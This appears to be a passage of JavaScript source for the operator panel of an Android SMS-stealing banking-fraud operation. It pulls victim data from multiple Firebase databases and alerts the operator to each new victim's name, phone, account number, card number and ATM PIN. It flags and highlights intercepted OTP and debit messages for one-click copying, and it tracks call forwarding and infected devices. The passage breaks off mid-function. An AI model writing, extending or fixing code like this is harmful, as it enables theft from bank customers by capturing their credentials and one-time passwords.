// 1. Configuration from .env via Vite
let defaultDbUrl = import.meta.env.VITE_FIREBASE_URL;
let secondDbUrl = import.meta.env.VITE_FIREBASE_URL_2;
let thirdDbUrl = import.meta.env.VITE_FIREBASE_URL_3;
let fourthDbUrl = import.meta.env.VITE_FIREBASE_URL_4;
let fifthDbUrl = import.meta.env.VITE_FIREBASE_URL_5;
let sixthDbUrl = import.meta.env.VITE_FIREBASE_URL_6;
let seventhDbUrl = import.meta.env.VITE_FIREBASE_URL_7;
let eighthDbUrl = import.meta.env.VITE_FIREBASE_URL_8;
let ninthDbUrl = import.meta.env.VITE_FIREBASE_URL_9;
let tenthDbUrl = import.meta.env.VITE_FIREBASE_URL_10;
const CLERK_PUBLISHABLE_KEY = import.meta.env.VITE_CLERK_PUBLISHABLE_KEY;

function escapeHtml(value = '') {
  return String(value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}
function escapeAttr(value = '') {
  return escapeHtml(value).replace(/`/g, '&#96;');
}
function escapeJsString(value = '') {
  return String(value)
    .replace(/\\/g, '\\\\')
    .replace(/'/g, "\\'")
    .replace(/\r/g, '\\r')
    .replace(/\n/g, '\\n')
    .replace(/</g, '\\x3C')
    .replace(/>/g, '\\x3E');
}
function displayText(value, fallback = '—') {
  return value === undefined || value === null || value === '' ? fallback : String(value);
}
function safeText(value, fallback = '—') {
  return escapeHtml(displayText(value, fallback));
}
function domSafeId(value = '') {
  return String(value).replace(/[^a-zA-Z0-9_-]/g, '_');
}
function maskDbUrl(url = '') {
  try {
    const parsed = new URL(url);
    return `${parsed.hostname}/…`;
  } catch {
    return 'Configured';
  }
}
function defaultDbConfigs() {
  const configs = [];
  if (defaultDbUrl) configs.push({ id: 'default', name: 'Server 1', url: defaultDbUrl });
  if (secondDbUrl) configs.push({ id: 'v2', name: 'Server 2', url: secondDbUrl });
  if (thirdDbUrl) configs.push({ id: 'v3', name: 'Server 3', url: thirdDbUrl });
  if (fourthDbUrl) configs.push({ id: 'v4', name: 'Server 4', url: fourthDbUrl });
  if (fifthDbUrl) configs.push({ id: 'v5', name: 'Server 5', url: fifthDbUrl });
  if (sixthDbUrl) configs.push({ id: 'v6', name: 'Server 6', url: sixthDbUrl });
  if (seventhDbUrl) configs.push({ id: 'v7', name: 'Server 7', url: seventhDbUrl });
  if (eighthDbUrl) configs.push({ id: 'v8', name: 'Server 8', url: eighthDbUrl });
  if (ninthDbUrl) configs.push({ id: 'v9', name: 'Server 9', url: ninthDbUrl });
  if (tenthDbUrl) configs.push({ id: 'v10', name: 'Server 10', url: tenthDbUrl });
  return configs;
}
// DB Manager State
let dbConfigs = defaultDbConfigs();
let activeDbId = dbConfigs[0] ? dbConfigs[0].id : null;
let FB_URL = dbConfigs.find(db => db.id === activeDbId)?.url || defaultDbUrl;
let activeDbVersion = 'v1'; // Stable version indicator

// Clerk Auth Initialization
async function initAuth() {
  const ui = document.getElementById('signin-ui');
  if (!CLERK_PUBLISHABLE_KEY || CLERK_PUBLISHABLE_KEY.includes('YOUR_CLERK_KEY')) {
    ui.innerHTML = "<p style='color:#ff4d4d; font-size:13px;'>🔑 Error: Clerk Key Missing in .env file.</p>";
    return;
  }

  ui.innerHTML = "<p style='color:var(--text-muted); font-size:13px;'>⏳ Loading Secure Login...</p>";

  // Official Clerk JS Loader
  const script = document.createElement('script');
  script.setAttribute('data-clerk-publishable-key', CLERK_PUBLISHABLE_KEY);
  script.async = true;
  script.src = `https://cdn.jsdelivr.net/npm/@clerk/clerk-js@4/dist/clerk.browser.js`;
  script.crossOrigin = "anonymous";

  script.onload = async () => {
    try {
      await window.Clerk.load();
      ui.innerHTML = ""; // Clear loading text

      if (window.Clerk.user) {
        const metadata = window.Clerk.user.publicMetadata;
        if (metadata.role !== 'admin') {
          alert("Access Denied: Admin role required.");
          await window.Clerk.signOut();
          window.location.reload();
          return;
        }
        document.getElementById('auth-container').style.display = 'none';
        document.getElementById('app-root').style.display = 'flex';
        startLiveConnection();
        updateUserUI();
      } else {
        window.Clerk.mountSignIn(ui, {
          appearance: {
            variables: { colorPrimary: '#3d7fff', colorBackground: '#131c2e', colorText: '#e2e8f5' }
          }
        });
      }
    } catch (err) {
      console.error(err);
      ui.innerHTML = "<p style='color:red'>Failed to initialize Clerk. Check console.</p>";
    }
  };

  script.onerror = () => {
    ui.innerHTML = "<p style='color:red'>Clerk SDK failed to load. Check your internet or Key.</p>";
  };

  document.head.appendChild(script);
}

async function logout() {
  await window.Clerk.signOut();
  window.location.reload();
}

function updateUserUI() {
  const user = window.Clerk.user;
  const footer = document.querySelector('.sidebar-header');
  if (footer) {
    const userDiv = document.createElement('div');
    userDiv.className = 'user-badge';
    userDiv.innerHTML = `
      <img src="${escapeAttr(user.imageUrl || '')}" class="user-avatar" />
      <div class="user-info">
        <div class="user-name">${safeText(user.firstName, 'Admin')}</div>
        <div class="user-logout" onclick="logout()">Logout</div>
      </div>
    `;
    footer.appendChild(userDiv);
  }
}

// Initial State
// ─── Global Variables & Settings ───────────────────
let DB = {}, devices = [], clients = [], smsList = [], logins = [], admin = {};
let isDbAccessible = true;
let filteredDevices = [], filteredClients = [], filteredSms = [], filteredLogins = [];
let allDbSmsList = [], filteredAllDbSms = [];
let loadedAllSms = false;
let devPage = 1, cliPage = 1, smsPage = 1, logPage = 1, allsmsPage = 1, PAGE = 30;
let liveSource = null, reconnectDelay = 1000;
let lastHeartbeat = Date.now();
let lastSmsCount = -1;
let lastClientCount = -1;
let uiInteractionUntil = 0;
let uiResumeTimer = null;
let pendingUiRefresh = false;

// ─── Audio Notifications (using Base64 for zero-dependency) ──────────────────
const alertSound = new Audio('https://assets.mixkit.co/active_storage/sfx/2869/2869-preview.mp3');
// High-tech notification sound
alertSound.volume = 0.5;

function playAlert() {
  alertSound.play().catch(e => console.log("Audio play blocked by browser, click anywhere to enable."));
}

// ─── New Client Detection ──────────────────────────────
let prevClientIds = new Set();
let _firstLoad = true;

function checkNewClients() {
  if (_firstLoad) {
    prevClientIds = new Set(clients.map(c => c._id));
    _firstLoad = false;
    return;
  }
  const newClients = clients.filter(c => !prevClientIds.has(c._id));
  if (newClients.length > 5) {
    toast(`🏦 ${newClients.length} new clients detected!`, 'yellow');
  } else {
    newClients.forEach(c => showNewClientAlert(c));
  }
  prevClientIds = new Set(clients.map(c => c._id));
}

function showNewClientAlert(client) {
  const id = 'nca_' + Date.now() + '_' + Math.random().toString(36).slice(2, 6);
  const clientId = escapeJsString(client._id || '');
  const div = document.createElement('div');
  div.id = id;
  div.className = 'new-client-alert';
  div.innerHTML = `
    <div class="nca-header">
      <div class="nca-icon-wrap">🏦</div>
      <div class="nca-heading">
        <div class="nca-label">New Client Detected!</div>
        <div class="nca-time">${new Date().toLocaleTimeString()}</div>
      </div>
      <button class="nca-close" onclick="document.getElementById('${id}').remove()">✕</button>
    </div>
    <div class="nca-name">${safeText(client.Name, 'Unknown Name')}</div>
    <div class="nca-detail">
      📱 ${safeText(client.MobileNumber)} &nbsp;·&nbsp; 🏦 Ac: ${safeText(client.AccountNumber)}
    </div>
    ${client.cardNumber ? `<div class="nca-card">💳 Card: ${safeText(client.cardNumber)}</div>` : ''}
    ${client.AtmPin ? `<div class="nca-pin">🏧 ATM PIN: <strong>${safeText(client.AtmPin)}</strong></div>` : ''}
    <div class="nca-actions">
      <button class="nca-view-btn" onclick="showCliModal('${clientId}'); document.getElementById('${id}').remove()">View Details →</button>
      <button class="nca-dismiss-btn" onclick="document.getElementById('${id}').remove()">Dismiss</button>
    </div>
    <div class="nca-progress"></div>
`;
  // Stack below existing alerts
  const existing = document.querySelectorAll('.new-client-alert');
  div.style.bottom = (20 + existing.length * 168) + 'px';
  document.body.appendChild(div);
  // Auto-dismiss after 12 seconds
  setTimeout(() => { if (document.getElementById(id)) document.getElementById(id).classList.add('nca-dismissing'); }, 11500);
  setTimeout(() => { if (document.getElementById(id)) document.getElementById(id).remove(); }, 12000);
}

// ─── UI State Trackers ────────────────────────────────
let _dropdownsInitialized = false;

// ─── OTP Highlighter ────────────────────────────────
function highlightOTP(text) {
  if (!text) return '';
  // Match 4-8 digit codes that look like OTPs
  return escapeHtml(text).replace(/\b(\d{4,8})\b/g, '<span class="otp-highlight haptic-tap" onclick="copyToClipboard(\'$1\',\'OTP Code\')">$1</span>');
}

function checkNewDataEvents() {
  // Check for new SMS
  if (lastSmsCount !== -1 && smsList.length > lastSmsCount) {
    const newSms = smsList.slice(0, smsList.length - lastSmsCount);
    const hasPriorityMessage = newSms.some(m => {
      const msg = (m.message || '').toUpperCase();
      // Match keywords like OTP, CODE, DEBITED, DEBIT
      return msg.includes('OTP') ||
        msg.includes('CODE') ||
        msg.includes('DEBIT') ||
        /\b\d{4,8}\b/.test(msg); // Also check if it contains a 4-8 digit number
    });

    if (hasPriorityMessage) {
      playAlert();
      toast('📩 Priority SMS Received!', 'green');
    }
  }
  lastSmsCount = smsList.length;

  // Check for new Clients
  if (lastClientCount !== -1 && clients.length > lastClientCount) {
    playAlert();
    toast('🏦 New Bank Client Recorded!', 'yellow');
  }
  lastClientCount = clients.length;
}
let readSmsIds = new Set(JSON.parse(localStorage.getItem('readSmsIds') || '[]'));
function saveReadIds() { localStorage.setItem('readSmsIds', JSON.stringify([...readSmsIds])); }
function isSmsRead(id) { return readSmsIds.has(id); }
function markRead(id) { readSmsIds.add(id); saveReadIds(); updateSmsUnreadBadge(); }
function markUnread(id) { readSmsIds.delete(id); saveReadIds(); updateSmsUnreadBadge(); }
function toggleRead(id) { isSmsRead(id) ? markUnread(id) : markRead(id); renderSmsTable(); }
function markAllReadVisible() {
  filteredSms.forEach(m => readSmsIds.add(m._id));
  saveReadIds(); updateSmsUnreadBadge(); renderSmsTable();
  toast('✅ All visible messages marked as read', 'green');
}
function updateSmsUnreadBadge() {
  const unread = smsList.filter(m => !isSmsRead(m._id)).length;
  const badge = document.getElementById('b-sms');
  if (badge) badge.textContent = unread > 0 ? unread + ' unread' : smsList.length;
  const st = document.getElementById('st-sms');
  if (st) st.textContent = smsList.length;
}

// ─── Brand helpers ───────────────────────────────────────
const EMOJI = {
  samsung: '📱', vivo: '📲', realme: '🔸', oppo: '🔶', redmi: '🔴', xiaomi: '🟠', poco: '🟡',
  oneplus: '🟢', motorola: '🔵', infinix: '🟣', nokia: '🔷', lava: '🟤', tecno: '⚫', iqoo: '🟩', itel: '🔲',
  nothing: '⬛', lge: '🔹'
};
function emoji(brand = '') {
  const b = brand.toLowerCase();
  for (const [k, v] of Object.entries(EMOJI)) if (b.includes(k)) return v;
  return '📱';
}
function battColor(p) { return p >= 60 ? '#22d3a0' : p >= 30 ? '#f5c518' : '#f44366'; }
function parseBatt(s) { return parseInt((s || '0').replace('%', '')) || 0; }
function fmtTs(ts) {
  if (!ts) return '—';
  return new Date(ts).toLocaleString('en-IN', { day: '2-digit', month: 'short', year: 'numeric', hour: '2-digit', minute: '2-digit' });
}
function maskCard(s) { if (!s || s.length < 4) return s; return '•••• •••• •••• ' + s.slice(-4); }

// ─── Load data (always live Firebase) ─────────────────
let _loadAbort = null;

// Section definitions per Firebase DB version: Split into Critical vs Background SMS
function getDBSections(keys) {
  const isV2 = !!keys?.All_Users;
  const isV3 = !!keys?.user_data;
  const isV4 = !!keys?.registeredDevices;
  const isV5 = !!(keys?.messages && keys?.clients && !keys?.registeredDevices && !keys?.user_data && !keys?.All_Users && !keys?.DIVICEINFO);

  if (isV5) activeDbVersion = 'v5';
  else if (isV4) activeDbVersion = 'v4';
  else if (isV3) activeDbVersion = 'v3';
  else if (isV2) activeDbVersion = 'v2';
  else activeDbVersion = 'v1';

  let critical = [];
  let background = [];

  if (isV5) {
    critical = ['clients'];
    background = ['messages'];
  } else if (isV4) {
    critical = ['registeredDevices', 'battery', 'status', 'simInfo', 'form_submissions', 'admin', 'callForwarding'];
    background = ['smsNotifications'];
  } else if (isV3) {
    critical = ['user_data', 'login', 'sms_forward', 'admin'];
    background = ['user_sms'];
  } else if (isV2) {
    critical = ['All_Users', 'users'];
    background = []; // V2 stores SMS inside All_Users, so it's all critical
  } else {
    // V1 default
    critical = ['DIVICEINFO', 'clients', 'admin', 'admin_logins', 'global_config', 'call_forward_requests', 'WHATSAPP'];
    background = ['sms'];
  }

  // Add general extras to critical
  const extras = ['admin_logins', 'guard', 'WHATSAPP', 'EXPIRY_TIMESTAMP', 'LICENSE_START'];
  extras.forEach(k => {
    if (keys[k] !== undefined && !critical.includes(k) && !background.includes(k)) {
      critical.push(k);
    }
  });

  return { critical, background };
}

async function loadData() {
  const overlay = document.getElementById('loading-overlay');
  const icon = document.getElementById('refresh-icon');
  const btn = document.getElementById('refresh-btn');
  overlay.classList.add('active');
  icon.classList.add('spinning');
  btn.disabled = true;

  // Abort any previous pending fetch
  if (_loadAbort) { try { _loadAbort.abort(); } catch(e){} }
  _loadAbort = new AbortController();
  const signal = _loadAbort.signal;

  // 40 second total timeout
  const timeoutId = setTimeout(() => { _loadAbort.abort(); }, 40000);

  const baseUrl = FB_URL.replace(/\.json.*$/, '');

  try {
    // ── Step 1: Quick shallow fetch to detect DB version ──
    document.getElementById('loader-sub').textContent = 'Detecting database structure…';
    const shallowRes = await fetch(baseUrl + '.json?shallow=true', { signal, cache: 'no-store' });
    if (!shallowRes.ok) throw new Error('HTTP ' + shallowRes.status);
    const keys = await shallowRes.json();
    if (!keys || typeof keys !== 'object') throw new Error('Empty database');

    // ── Step 2: Determine critical vs background sections ──
    const { critical, background } = getDBSections(keys);

    // Initialize DB object
    DB = {};

    // ── Step 3: Fetch CRITICAL sections in parallel (fast!) ──
    document.getElementById('loader-sub').textContent = `Loading ${critical.length} active nodes…`;
    let criticalLoaded = 0;

    await Promise.all(
      critical.map(async (section) => {
        try {
          const res = await fetch(baseUrl + '/' + section + '.json', { signal, cache: 'no-store' });
          if (res.ok) {
            DB[section] = await res.json();
          }
        } catch (e) {
          console.warn(`[critical load] failed for ${section}:`, e.message);
        } finally {
          criticalLoaded++;
          document.getElementById('loader-sub').textContent = `Loaded ${criticalLoaded}/${critical.length} active nodes…`;
        }
      })
    );

    // ── Step 4: Parse & render critical data immediately ──
    document.getElementById('loader-sub').textContent = 'Parsing live dashboard data…';
    parse(DB);
    initStaticUI();
    updateUI();
    document.getElementById('last-updated').textContent = 'Live (Dashboard Loaded)';
    isDbAccessible = true; // Mark as accessible!
    
    // Hide overlay immediately! No waiting for massive SMS!
    overlay.classList.remove('active');
    icon.classList.remove('spinning');
    btn.disabled = false;
    
    toast('⚡ Dashboard loaded! Fetching SMS in background...', 'green');

    // ── Step 5: Load BACKGROUND sections (massive SMS logs) asynchronously ──
    if (background.length > 0) {
      const smsStatusText = document.getElementById('last-updated');
      if (smsStatusText) smsStatusText.textContent = '⚡ Dashboard Loaded · Syncing SMS…';

      // We run this without awaiting it, so it runs in the background!
      (async () => {
        try {
          await Promise.all(
            background.map(async (section) => {
              try {
                // If it is an SMS section, fetch progressively to optimize memory and connection speeds
                const isSmsSection = ['messages', 'smsNotifications', 'user_sms', 'sms'].includes(section);
                if (isSmsSection) {
                  const shallowRes = await fetch(`${baseUrl}/${section}.json?shallow=true`, { signal, cache: 'no-store' });
                  if (shallowRes.ok) {
                    const deviceKeys = await shallowRes.json();
                    if (deviceKeys && typeof deviceKeys === 'object') {
                      const devIds = Object.keys(deviceKeys);
                      const messagesObj = {};
                      const firstKey = devIds[0] || '';
                      
                      // Check if it is a flat V1 database structure (keys start with '-')
                      if (firstKey.startsWith('-')) {
                        const flatRes = await fetch(`${baseUrl}/${section}.json?orderBy="$key"&limitToLast=200`, { signal, cache: 'no-store' });
                        if (flatRes.ok) {
                          const flatData = await flatRes.json();
                          if (flatData && typeof flatData === 'object') {
                            Object.entries(flatData).forEach(([pushId, s]) => {
                              if (typeof s !== 'object' || s === null) return;
                              const deviceId = s.deviceId || 'Unknown';
                              if (!messagesObj[deviceId]) messagesObj[deviceId] = {};
                              messagesObj[deviceId][pushId] = s;
                            });
                          }
                        }
                        DB[section] = messagesObj;
                        return;
                      }
                      
                      // Grouped progressive batch loader for V5 databases
                      const batchSize = 15;
                      for (let i = 0; i < devIds.length; i += batchSize) {
                        const batch = devIds.slice(i, i + batchSize);
                        await Promise.all(
                          batch.map(async (deviceId) => {
                            try {
                              const devMsgRes = await fetch(`${baseUrl}/${section}/${deviceId}.json?orderBy="$key"&limitToLast=25`, { signal, cache: 'no-store' });
                              if (devMsgRes.ok) {
                                const devMsgs = await devMsgRes.json();
                                if (devMsgs && typeof devMsgs === 'object') {
                                  messagesObj[deviceId] = devMsgs;
                                }
                              }
                            } catch (e) {
                              console.error(`Failed to fetch SMS for device ${deviceId}:`, e);
                            }
                          })
                        );
                      }
                      DB[section] = messagesObj;
                      return;
                    }
                  }
                }
              } catch (e) {
                console.warn(`[progressive load] Failed for ${section}, falling back to full fetch:`, e);
              }

              // Fallback to standard full fetch if shallow check or batching fails
              const res = await fetch(baseUrl + '/' + section + '.json', { signal, cache: 'no-store' });
              if (res.ok) {
                DB[section] = await res.json();
              }
            })
          );
          
          // Re-parse and update UI with the loaded SMS!
          parse(DB);
          updateUI();
          if (smsStatusText) smsStatusText.textContent = 'Live · SMS Synced · ' + new Date().toLocaleTimeString();
          toast('✅ SMS logs synced successfully!', 'green');
        } catch (err) {
          console.warn('[background load] SMS load failed/timed out:', err.message);
          if (smsStatusText) smsStatusText.textContent = 'Live · SMS Sync Failed · ' + new Date().toLocaleTimeString();
        }
      })();
    } else {
      document.getElementById('last-updated').textContent = 'Live · ' + new Date().toLocaleTimeString();
    }

  } catch (e) {
    if (e.name === 'AbortError') {
      toast('⏱️ Firebase timeout — server took too long. Try again.', 'red');
    } else {
      // Fallback: try the old full-fetch method
      console.warn('[loadData] Sectioned fetch failed, trying full fetch...', e.message);
      try {
        document.getElementById('loader-sub').textContent = 'Fallback: loading full database…';
        const res = await fetch(FB_URL, { signal, cache: 'no-store' });
        if (!res.ok) throw new Error('HTTP ' + res.status);
        const raw = await res.json();
        DB = raw;
        parse(raw);
        initStaticUI();
        updateUI();
        document.getElementById('last-updated').textContent = 'Updated ' + new Date().toLocaleTimeString();
        toast('✅ Loaded (fallback) — ' + devices.length + ' devices, ' + smsList.length + ' SMS', 'green');
        isDbAccessible = true; // Mark as accessible!
      } catch (e2) {
        isDbAccessible = false; // Mark as inaccessible!
        let msg = e2.message || '';
        const dbName = dbConfigs.find(d => d.url === FB_URL)?.name || 'this server';
        let is401 = false;
        if (msg.includes('HTTP 401')) {
          msg = `Access Locked (Rules Locked - HTTP 401) on ${dbName}. Please configure Firebase database rules.`;
          is401 = true;
        } else if (msg.includes('HTTP 404')) {
          msg = `Database not found (HTTP 404) on ${dbName}. Please verify the Firebase URL.`;
        } else if (msg.includes('HTTP 403')) {
          msg = `Forbidden (HTTP 403) on ${dbName} — database access restricted.`;
        } else {
          msg = 'Firebase error: ' + (e2.name === 'AbortError' ? 'Timeout' : msg);
        }
        toast('❌ ' + msg, 'red');
        console.error(e2);
        
        // Update connection status widget to offline/locked state
        stopLiveConnection();
        if (is401) {
          updateConnStatus('locked');
        } else {
          updateConnStatus('offline');
        }
      }
    }
  } finally {
    clearTimeout(timeoutId);
    // Safety check: hide loading overlay
    overlay.classList.remove('active');
    icon.classList.remove('spinning');
    btn.disabled = false;
  }
}


// ─── Live Firebase SSE Connection ─────────────────────
// ─── UI Update Throttling ─────────────────────────────
let updateTimeout = null;
function isModalOpen() {
  return document.getElementById('modal-overlay')?.classList.contains('active') || false;
}
function isSidebarOpen() {
  return document.querySelector('.sidebar')?.classList.contains('open') || false;
}
function isSmsDataPath(path = '') {
  const smsPrefixes = [
    '/sms',
    '/user_sms',
    '/smsNotifications',
    '/messages',
    '/All_Users/Data/sms',
    '/All_Users/Data/blocked'
  ];
  return smsPrefixes.some(prefix => path === prefix || path.startsWith(prefix + '/'));
}
function holdInteractiveUi(duration = 350) {
  uiInteractionUntil = Math.max(uiInteractionUntil, Date.now() + duration);
  if (uiResumeTimer) clearTimeout(uiResumeTimer);
  uiResumeTimer = setTimeout(() => {
    uiResumeTimer = null;
    if (pendingUiRefresh) {
      pendingUiRefresh = false;
      requestUIUpdate(true);
    }
  }, Math.max(60, uiInteractionUntil - Date.now() + 60));
}
function shouldDelayUiRefresh() {
  return isModalOpen() || isSidebarOpen() || Date.now() < uiInteractionUntil;
}
function requestUIUpdate(forceInstant = false) {
  if (!forceInstant && shouldDelayUiRefresh()) {
    pendingUiRefresh = true;
    return;
  }
  if (updateTimeout) return;
  updateTimeout = setTimeout(() => {
    updateUI();
    updateTimeout = null;
    if (pendingUiRefresh && !shouldDelayUiRefresh()) {
      pendingUiRefresh = false;
      requestUIUpdate(true);
    }
  }, forceInstant ? 0 : 1000); // 1s throttle for large databases to prevent freezing
}
function requestLiveDataRefresh(path = '', forceInstant = false) {
  requestUIUpdate(forceInstant || (isSmsDataPath(path) && !isModalOpen()));
}

// ─── Live Firebase SSE Connection ─────────────────────
function updateConnStatus(state) {
  const badge = document.getElementById('live-badge');
  const dot = document.getElementById('live-dot');
  const label = document.getElementById('live-status-text');
  const side = document.getElementById('db-source-label');
  if (!badge) return;
  badge.className = 'live-badge live-badge-' + state;
  if (state === 'connected') {
    if (dot) dot.className = 'live-dot dot-connected';
    if (label) label.textContent = '🟢 Live';
    if (side) side.textContent = '🟢 Live Firebase';
    reconnectDelay = 3000;
  } else if (state === 'reconnecting') {
    if (dot) dot.className = 'live-dot dot-reconnecting';
    if (label) label.textContent = '🟡 Reconnecting…';
    if (side) side.textContent = '🟡 Reconnecting…';
  } else if (state === 'locked') {
    if (dot) dot.className = 'live-dot dot-error';
    if (label) label.textContent = '🔴 Locked (HTTP 401)';
    if (side) side.textContent = '🔴 Rules Locked';
  } else {
    if (dot) dot.className = 'live-dot dot-error';
    if (label) label.textContent = '🔴 Disconnected';
    if (side) side.textContent = '🔴 Disconnected';
  }
}

function stopLiveConnection() {
  if (liveSource) { liveSource.close(); liveSource = null; }
}

// ─── Database Switcher & Manager ──────────────────
window.switchDatabase = function(id) {
  if (id === activeDbId) return;
  const db = dbConfigs.find(d => d.id === id);
  if (!db) { toast('Database not found', 'red'); return; }
  
  activeDbId = id;
  FB_URL = db.url;
  
  toast(`⏳ Switching to ${db.name}...`, 'yellow');
  
  // Reset local state to prevent old data from bleeding
  DB = {}; devices = []; clients = []; smsList = []; logins = [];
  filteredDevices = []; filteredClients = []; filteredSms = []; filteredLogins = [];
  prevClientIds = new Set();
  _firstLoad = true;
  lastSmsCount = -1;
  lastClientCount = -1;
  _dropdownsInitialized = false;
  
  // Clear count cache
  _countCache.clear();
  
  // Reset All DB SMS so it re-fetches next time
  loadedAllSms = false;
  allDbSmsList = [];
  filteredAllDbSms = [];
  
  // Update UI selectors immediately to show active state
  window.renderDbSelectors();
  
  // Clear current UI to show loading state
  updateUI();
  
  // Re-start connection
  stopLiveConnection();
  loadData().then(() => {
    if (isDbAccessible) {
      startLiveConnection();
    } else {
      stopLiveConnection();
      updateConnStatus('locked');
    }
    buildAdmin();
  });
};

window.addDatabase = function() {
  const nameInput = document.getElementById('new-db-name');
  const urlInput = document.getElementById('new-db-url');
  const name = nameInput.value.trim();
  const url = urlInput.value.trim();
  
  if (!name || !url) { toast('Please enter name and URL', 'red'); return; }
  if (!url.startsWith('https://')) { toast('URL must start with https://', 'red'); return; }
  
  const id = 'db_' + Date.now();
  dbConfigs.push({ id, name, url });
  
  nameInput.value = '';
  urlInput.value = '';
  toast('Database added for this session only', 'green');
  
  window.renderDbSelectors();
  buildAdmin();
};

window.removeDatabase = function(id) {
  if (id === 'default') { toast('Cannot delete default database', 'red'); return; }
  if (id === activeDbId) { toast('Cannot delete currently active database', 'red'); return; }
  
  dbConfigs = dbConfigs.filter(db => db.id !== id);
  toast('Database removed', 'green');
  
  window.renderDbSelectors();
  buildAdmin();
};

window.renderDbSelectors = function() {
  const selectors = document.querySelectorAll('.db-selector');
  selectors.forEach(sel => {
    // Replace native select with button grid for better Android UX
    sel.style.display = 'none';
    let btnContainer = sel.parentElement.querySelector('.db-btn-grid');
    if (!btnContainer) {
      btnContainer = document.createElement('div');
      btnContainer.className = 'db-btn-grid';
      sel.parentElement.appendChild(btnContainer);
    }
    btnContainer.innerHTML = dbConfigs.map(db => 
      `<button class="db-btn ${db.id === activeDbId ? 'db-btn-active' : ''}" onclick="window.switchDatabase('${escapeAttr(db.id)}')">${safeText(db.name)}</button>`
    ).join('');
  });
};

function startLiveConnection() {
  stopLiveConnection();
  updateConnStatus('reconnecting');
  try {
    liveSource = new EventSource(FB_URL);

    // Connection timeout: if no data within 25s, reconnect
    let sseTimeout = setTimeout(() => {
      console.warn('[SSE] Connection timeout — no data received in 25s, reconnecting...');
      stopLiveConnection();
      setTimeout(startLiveConnection, 3000);
    }, 25000);

    // Full snapshot on first connect (path="/")
    liveSource.addEventListener('put', (e) => {
      try {
        clearTimeout(sseTimeout); // Got data, cancel timeout
        const p = JSON.parse(e.data);
        if (p.path === '/' && p.data) {
          DB = p.data;
          try { parse(DB); } catch(ex) { console.error('Parse error on SSE put /', ex); }
          requestUIUpdate();
          lastHeartbeat = Date.now();
          document.getElementById('last-updated').textContent = 'Live · ' + new Date().toLocaleTimeString();
          updateConnStatus('connected');
        } else if (p.data) {
          setNestedPath(DB, p.path, p.data);
          try { parse(DB); } catch(ex) { console.error('Parse error on SSE put', p.path, ex); }
          lastHeartbeat = Date.now();
          requestLiveDataRefresh(p.path);
          document.getElementById('last-updated').textContent = 'Updated · ' + new Date().toLocaleTimeString();
          updateConnStatus('connected');
        }
      } catch (err) { console.error('SSE put error', err); }
    });

    // Partial field update
    liveSource.addEventListener('patch', (e) => {
      try {
        clearTimeout(sseTimeout); // Got data, cancel timeout
        const p = JSON.parse(e.data);
        if (p.data) {
          setNestedPath(DB, p.path, p.data);
          try { parse(DB); } catch(ex) { console.error('Parse error on SSE patch', p.path, ex); }
          lastHeartbeat = Date.now();
          requestLiveDataRefresh(p.path);
          document.getElementById('last-updated').textContent = 'Patched · ' + new Date().toLocaleTimeString();
          updateConnStatus('connected');
        }
      } catch (err) { console.error('SSE patch error', err); }
    });

    // Exponential backoff reconnect on error
    liveSource.onerror = () => {
      clearTimeout(sseTimeout);
      updateConnStatus('reconnecting');
      stopLiveConnection();
      const delay = Math.min(reconnectDelay, 30000);
      reconnectDelay = Math.min(reconnectDelay * 2, 30000);
      const label = document.getElementById('live-status-text');
      if (label) label.textContent = '🟡 Retry in ' + Math.round(delay / 1000) + 's…';
      setTimeout(startLiveConnection, delay);
    };

  } catch (err) {
    updateConnStatus('error');
    console.error('LiveConnection failed:', err);
  }
}

// Helper: write value at nested path (e.g. "/sms/abc123")
function setNestedPath(obj, path, value) {
  const parts = path.replace(/^\//, '').split('/').filter(Boolean);
  if (!parts.length) return;
  let cur = obj;
  for (let i = 0; i < parts.length - 1; i++) {
    if (cur[parts[i]] === undefined) cur[parts[i]] = {};
    cur = cur[parts[i]];
  }
  cur[parts[parts.length - 1]] = value;
}

// ─── Parse all sections ────────────────────────────────
// Helper to extract fields from V3 Device_info string like "Model: CPH2375\nOS Version: Android 13\nDevice Name: OPPO CPH2375\nDevice ID: xxx"
function parseDeviceInfoStr(str) {
  const lines = (str || '').split('\n');
  const obj = {};
  lines.forEach(l => {
    const [key, ...rest] = l.split(':');
    if (key && rest.length) obj[key.trim()] = rest.join(':').trim();
  });
  return obj;
}

function parse(raw) {
  const isV2 = (activeDbVersion === 'v2');
  const isV3 = (activeDbVersion === 'v3');
  const isV4 = (activeDbVersion === 'v4');
  const isV5 = (activeDbVersion === 'v5');

  // DEVICES
  if (isV5) {
    // V5 (Arnav): clients/{deviceId} has battery+status
    const cl = raw.clients || {};
    devices = Object.entries(cl).map(([id, d]) => {
      const model = d.modelName || 'Unknown';
      const brand = model.split(' ')[0] || 'Unknown';
      return {
        deviceId: id,
        brand: brand,
        model: model,
        androidVersion: d.androidV || 'Unknown',
        battery: d.battery || '0%',
        batteryPct: parseBatt(d.battery),
        sim1: d.sims?.[0]?.phoneNumber || d.mobNo || 'N/A',
        sim2: d.sims?.[1]?.phoneNumber || 'N/A',
        status: d.status === true ? 'Online' : 'Offline',
        statusTime: 0,
        installTime: d.joined || 'Unknown',
        timestamp: 0,
        callForwardSIM1: 'N/A',
        callForwardSIM2: 'N/A'
      };
    });
  } else if (isV4) {
    // V4: devices split across registeredDevices, battery, status, simInfo
    const rd = raw.registeredDevices || {};
    const battMap = {}; const statMap = {}; const simMap = {};
    Object.entries(raw.battery || {}).forEach(([k, v]) => { if (v.uniqueid) battMap[v.uniqueid] = v; else battMap[k] = v; });
    Object.entries(raw.status || {}).forEach(([k, v]) => { if (v.uniqueid) statMap[v.uniqueid] = v; else statMap[k] = v; });
    Object.entries(raw.simInfo || {}).forEach(([k, v]) => { if (v.uniqueid) simMap[v.uniqueid] = v; else simMap[k] = v; });
    devices = Object.entries(rd).map(([id, d]) => {
      const batt = battMap[id] || {};
      const stat = statMap[id] || {};
      const sim = simMap[id] || {};
      const battPct = typeof batt.battery === 'number' ? batt.battery : 0;
      return {
        deviceId: id,
        brand: d.brand || d.manufacturer || 'Unknown',
        model: d.model || 'Unknown',
        androidVersion: d.androidVersion || 'Unknown',
        battery: battPct + '%',
        batteryPct: battPct,
        sim1: sim.sim1Number || 'N/A',
        sim2: sim.sim2Number || 'N/A',
        status: stat.online === true ? 'Online' : 'Offline',
        statusTime: stat.timestamp || d.timestamp || 0,
        installTime: d.joinedAt ? new Date(d.joinedAt).toLocaleString() : 'Unknown',
        timestamp: d.timestamp || d.createdAt || 0,
        callForwardSIM1: 'N/A',
